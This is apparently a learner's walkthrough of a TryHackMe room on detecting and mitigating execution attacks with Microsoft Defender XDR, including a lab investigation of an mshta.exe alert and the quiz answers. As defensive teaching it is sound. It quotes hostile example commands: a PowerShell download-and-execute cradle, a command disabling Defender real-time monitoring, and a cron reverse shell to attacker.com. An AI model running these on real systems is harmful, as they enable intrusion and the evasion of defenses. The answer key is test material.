# Defending Azure: XDR: Execution

### Task 1 - Introduction

**Execution** tactics form the foundation of cyber threats, allowing adversaries to launch malware, establish persistence, and move laterally into their targets. Understanding how **execution** tactics work is the first step in defending against it.

### Task 2 - Execution Attack Tactics

**Execution attack tactics** are the methods threat actors use to run malicious code, malware, or commands on a target system after gaining initial access. This phase is critical in the cyber kill chain because attackers cannot steal data, move laterally, maintain persistence, or disrupt operations (such as encrypting files or installing spyware) without executing code. Common techniques include abusing command-line and scripting tools (like PowerShell, CMD, and Bash), running infected executables or scripts (`.exe`, `.bat`, `.vbs`, `.js`, Python, shell scripts), automating payloads via scheduled tasks or cron jobs, and exploiting software vulnerabilities. Understanding these tactics strengthens defense and threat intelligence, and tools like Microsoft Defender use machine learning and behavioral analysis to detect and block them by monitoring malicious scripts, registry run keys or startup folder entries, scheduled tasks, Windows Management Instrumentation (WMI) abuse, and DLL search order hijacking.

**Answer the questions below**

> What technique is it when a threat actor tries to use command-line tools to execute malicious commands?
> 

Command and scripting

### Task 3 - Technique - PowerShell

Threat actors frequently abuse **PowerShell** a built-in Windows command-line and scripting tool to discover systems, automate attacks, and execute malicious code locally or remotely for unauthorized access. Because it is a legitimate administrative utility, attackers rely on it for fileless malware and living-off-the-land (LotL) execution in memory to evade detection (for example, launching `cmd.exe` via `Start-Process` to run `whoami /priv`). They also use it to download, obfuscate, or base64-encode scripts for inline execution (such as `IEX(New-Object Net.WebClient).DownloadString(...)`) and to weaken defenses, such as turning off real-time monitoring with `Set-MpPreference -DisableRealtimeMonitoring $true`.

This historical PowerShell example shows alert details and the **Process tree**. The separate Alert timeline tab is inactive. The alert comes from a different environment, so its severity, process details and layout can differ from Task 6.

![Earlier Defender PowerShell alert with Process tree selected and Alert timeline inactive.](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1742939539578.png)

Adversaries can leverage PowerShell cmdlets such as `Start-Process` to execute binaries or `Invoke-Command` to run commands locally or remotely. This enables the easy download and execution of executable files directly in memory from the Internet, bypassing disk-based defences. Additionally, it can be used to gather system information, extract credentials, and enumerate network details, making it a powerful tool for attackers.

**Mitigating Malicious PowerShell Execution**

To monitor PowerShell execution attacks, log all activity with **script block logging** and **module logging**, review event IDs 4104 (script block logging) and 4688 (process execution), identify obfuscated commands such as base64-encoded payloads in **EncodedCommand** arguments, detect PowerShell processes initiated by suspicious parent processes like winword.exe, powershell.exe (potential macro-based attacks), and monitoring network activity for outbound connections to suspicious domains.

Microsoft Defender XDR provides advanced detection and monitoring capabilities to identify malicious PowerShell activity. Security teams can implement controls to detect and mitigate PowerShell-based attacks:

- Enforce PowerShell Constrained Language Mode
- Block PowerShell v2, which lacks modern security logging
- Use attack surface reduction (ASR) rules to block suspicious script execution
- Enable Defender XDR’s endpoint detection and response (EDR) to flag PowerShell anomalies
- Integration with Microsoft Defender for Identity (MDI) and Defender for Cloud Apps (MDCA) to monitor PowerShell usage

**Answer the questions below**

> As part of mitigation, what rules can security admins configure to block suspicious script execution?
> 

Attack Surface Reduction

> Aside from running it locally, which other way can threat actors run PowerShell commands to execute a malicious payload?
> 

remotely

### Task 4 - Technique - Scheduled Task/Job

Threat actors frequently abuse task scheduling utilities like **Windows Task Scheduler** and **cron jobs** (on Linux/macOS) to automate malicious code execution, maintain persistence, and escalate privileges—making it one of the most common persistence techniques in the MITRE ATT&CK framework. Attackers leverage recurring schedules, startup triggers, and privileged account contexts, and can even schedule tasks remotely if proper authentication is met (such as via RPC and file and printer sharing on Windows). For example, they might use `schtasks /create /tn "UpdateTask" /tr "C:\malware.exe" /sc daily /st 12:00` to run malware daily on Windows, or `* * * * * /bin/bash -c "nc -e /bin/sh attacker.com 4444"` to maintain a persistent reverse shell via cron on Linux/macOS. Defending against this requires log monitoring and restricting task creation permissions.

![Earlier Microsoft Defender alert highlighting suspicious scheduled-task activity.](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1744636822657.png)

Scheduled tasks are a common persistence and execution method used by adversaries across different operating systems. Security teams should implement strict log monitoring and user access controls, prevent unauthorised task creation, and deploy endpoint detection and response (EDR) solutions to detect suspicious scheduling activity.

Malicious scheduled tasks or jobs can be detected by monitoring new processes being created and command lines executed from svchost.exe, or searching for running instances of schtasks.exe and analysing the event logs for the creation, modification, or deletion of these scheduled tasks.

**Mitigating Malicious Scheduled Task/Job Execution**

- **Monitor**: Configure Microsoft Defender XDR to monitor for suspicious task creation or modification activities. This includes detecting unusual patterns in scheduled tasks.
- **Implement application control**: Restrict the execution of unauthorised scripts or programs that could create malicious scheduled tasks.
- **Use automated attack disruption**: Microsoft Defender XDR can automatically disrupt attacks in progress by containing compromised assets. This feature limits the attack's spread and impact.
- **Operating system configuration**: Modify settings for scheduled tasks to execute under an authenticated account context rather than a system account and revoke permissions for server operators to create scheduled tasks.
- **Implement the least privilege principle**: Limit user privileges and prevent unauthorised administrators from setting up scheduled tasks on remote systems.

**Answer the questions below**

> What can be implemented to prevent unauthorised administrators from setting up scheduled tasks on remote systems?
> 

Least Privilege Principle

### Task 5 - Lab Instructions

Joined the Lab

### Task 6 - Lab: Detect and Investigate

Use **Show navigation → Investigation & response → Incidents & alerts → Incidents**. Choose the menu text. The pin changes your favourites. Keep the default priority filter and let the graph finish loading if a count briefly reads zero or an entity appears as Unknown.

1. Select **Cases** and change the **Last update time** filter to **6 Months**.
2. Open the case **Antivirus tampering and suspicious script activity on one endpoint** (Case ID 4).
3. On the attack graph, select **Expand attack graph to full screen**. If Defender shows a short tour, select **Next** through the tour, then select **Done**.

**Case ID 4** · Defense Evasion and Execution share this case. Match the ID beside the name if the title is shortened. Dates and order can vary.

![Cases list in Microsoft Defender with the Last update time filter set to 6 Months and the three lab cases. Account names are hidden.](https://cdn-images.tryhackme.com/user-uploads/6ae8594e46b6f2efabeb04f7/room-content/6ae8594e46b6f2efabeb04f7-5229cba7-8fa3-4b7c-a41e-89a271e2e455.png)

The case holds several alerts from the same device. In this room, you will focus on how the attacker ran code.

**Open the alert**

1. In the list of alerts, select **Use of living-off-the-land binary to run malicious code**.
2. Wait for the alert details to load. If the right pane is closed, select **Expand the side pane view** using the arrow at the top right. Then select **Open alert page**.

![Full-screen attack graph: the alert "Use of living-off-the-land binary to run malicious code" is selected and the panel on the right shows Open alert page. Names are hidden.](https://cdn-images.tryhackme.com/user-uploads/6ae8594e46b6f2efabeb04f7/room-content/6ae8594e46b6f2efabeb04f7-f4ede8d1-1b90-4782-882c-0e8c35570a22.png)

You met **living off the land** in Task 3: attackers use programs that Windows already trusts, so they don't need to bring their own. A **binary** is simply a program file.

**Follow the process tree**

The **Process tree** shows which process started which. Scroll down to the process marked with this alert, then select the arrow on its right to open it. Check three things:

1. **The process:** which Windows program was used
2. **The command line:** the text after the program's name. Here it contains a short script, so the attacker ran code without saving a script file.
3. **The parent process:** trace the connector one level up from the marked process. The row immediately above it can belong to another branch.

**Follow the connector.** Start at the orange marker at the bottom of this cropped tree. Follow the line left, then trace the same vertical line up to its origin. The short branch above the marker starts from that line too. It can be collapsed without hiding the marked process.

Use the blue chevron on the far right of the process row directly above the orange alert label to inspect its command line.

*Expanded row in a separate view. Read the fields in your own alert.*

![The process tree with one process opened to show its command line, process ID and file path. Program names and the command are hidden.](https://cdn-images.tryhackme.com/user-uploads/6ae8594e46b6f2efabeb04f7/room-content/6ae8594e46b6f2efabeb04f7-58853398-6bef-4031-aa8d-f088265792c2.png)

The graph shows **Defense evasion**. On the full alert page, **Categories** on the right lists both **Command and Control** and **Defense Evasion**. That can look odd in a room about execution. One action can serve several goals: the attacker runs code (execution) and hides behind a trusted program while doing it (defense evasion). Read the evidence, not only the label.

The device card at the top shows **High** risk for the device. The right pane shows **Low** severity for this particular alert. The same device also has two **High** severity alerts about attempts to turn off antivirus protection.

**Decide on a response**

If you confirm that the activity is malicious, a security team could use the device's menu (**...**) to:

- Isolate the device from the network
- Run an antivirus scan
- Collect an investigation package
- Restrict app execution
- Select **Initiate Live Response Session**

**Note:** Your lab account can only view data, so you cannot run these actions.

![The device menu on the alert page, with response actions such as Isolate Device and Run Antivirus Scan greyed out. Names are hidden.](https://cdn-images.tryhackme.com/user-uploads/6ae8594e46b6f2efabeb04f7/room-content/6ae8594e46b6f2efabeb04f7-c9962662-2b65-4db3-975f-78b107b40ab2.png)

For related activity, open the device menu and select **Go hunt**. Select **Run query** in the side pane. If the query fails, select **Open in advanced hunting**, dismiss any welcome prompt and select **Run query** again.

**Answer the questions below**

> Which Windows program did the attacker use to run the code?
> 

mshta.exe

> Which program did the script in the command line open?
> 

calc.exe

> Which process started the Windows program from question 1?
> 

powershell_ise.exe

### Task 7 - XDR: Prevent, Detect and Mitigate Execution Attacks

Microsoft Defender XDR can mitigate, prevent, and detect execution attacks often used by threat actors to execute malicious code or scripts. It uses a multi-layered approach across endpoints, identities, cloud apps, and email. In addition to previously stated prevention and mitigation techniques, here are Microsoft Defender-focused security controls security teams can implement to tackle execution attack tactics.

**Detection**

- Use Advanced hunting to detect attacks and malicious events across your environment.
    - Navigate to `Investigation & response > Hunting > Advanced hunting`
    - If a welcome prompt appears, select **Not now**. Open the **Schema** menu and select **Queries**. If you already see **Queries**, continue there.
    - Expand **Community queries** if needed, then open the **Microsoft 365 Defender** folder.
    - Click the **Execution** drop-down to see the different Execution query templates available to find Execution tactics-related activities

*This sample shows one time window. Your query results depend on which events fall within the selected range.*

![Microsoft Defender XDR Advanced hunting query interface](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1744227099001.png)

**Prevention**

- Ensure the following Microsoft Defender for Endpoint Attack Surface Reduction (ASR) Rules are in block mode to prevent malicious scripts from running.
    - **Block execution of potentially obfuscated scripts**: To prevent obfuscated scripts from running
    - **Block executable content from email client and webmail**: To prevent executable files (such as .exe, .dll, or .scr), Script files (such as a PowerShell .ps, VisualBasic .vbs, or JavaScript .js file) from launching from email opened within the Microsoft Outlook application, or Outlook.com and more.
    - **Block JavaScript or VBScript from launching downloaded executable content**: To prevent scripts from launching potentially malicious downloaded content.
    - **Enable Controlled Folder Access**: This is a separate feature, not an ASR rule. It stops untrusted applications from changing or deleting files in protected folders, such as Documents.

**Note:** You will not be able to access these settings due to permission restrictions.

*Earlier administrator example. Look for Endpoint security where this screenshot shows Endpoints.*

![Endpoint security policies screen under Endpoint in the Defender portal, highlighting Attack Surface Reduction Rules](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1744232884798.png)

- Configure Microsoft Defender Cloud Apps: Cloud App Control prevents execution attacks by providing real-time monitoring and blocking or restricting access to suspicious cloud apps where attackers could execute payloads. Review and enable the following policies; these policies can be modified for more automated actions if required.
    - Conditional Access app control
    - Threat detection policies
    - Access and session policies

In this earlier administrator view, open **Cloud Apps → Policies → Policy management**. The **Conditional access** tab is selected. Look under it for Access and Session policy options. This area is unavailable in the learner lab.

![Microsoft Defender cloud apps tab with Policy management select](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1744232885290.png)

- Configure Microsoft Defender for Office 365 to prevent execution attacks by leveraging advanced protection mechanisms across your email infrastructure. The following Defender for Office 365 features can help prevent Execution attack tactics:
    - Zero-hour auto purge (ZAP) is a security feature within Exchange Online Protection (EOP) that identifies and eliminates harmful phishing, spam, or malware emails that have already been sent to Exchange Online mailboxes. No extra configuration is required.
    - **Anti-phishing** policies will help detect and block phishing attempts that may deliver malicious payloads for execution.
    - **Safe Attachments** policies will help prevent the execution of harmful scripts or malware embedded in attachments.
    - **Safe Links** policies will block access to websites hosting malicious scripts or executables.

Microsoft Defender for Office 365 threat protection policies can be found under `Email & collaboration security > Policies & rules > Threat policies`

*Earlier administrator view. Email & collaboration is now labelled Email & collaboration security. Use Policies & rules → Threat policies. This is a reference for administrators. No policy change is required.*

![Microsoft Defender XDR Email &Collaboration tab with Policies & rules selected](https://cdn-images.tryhackme.com/user-uploads/6601e243753b8d484668851e/room-content/6601e243753b8d484668851e-1744232885504.png)

**Answer the questions below**

> On Microsoft Defender for Office 365, what security control will prevent the execution of harmful scripts or malware embedded in attachments?
> 

Safe Attachment

> On Microsoft Defender for Endpoint, what ASR rule do you need to prevent scripts from launching potentially malicious downloaded content?
> 

Block JavaScript or VBScript from launching downloaded executable content

> The Microsoft Defender for Endpoint's device discovery should be set to 'standard discovery' is a prerequisite for which mitigation and response?
> 

automatic attack disruption

### Task 8 - Conclusion

We learnt execution attack tactics and Microsoft Defender XDR's comprehensive approach to securing an organisation's digital environment through a layered defence strategy, ensuring enhanced protection against execution attacks.
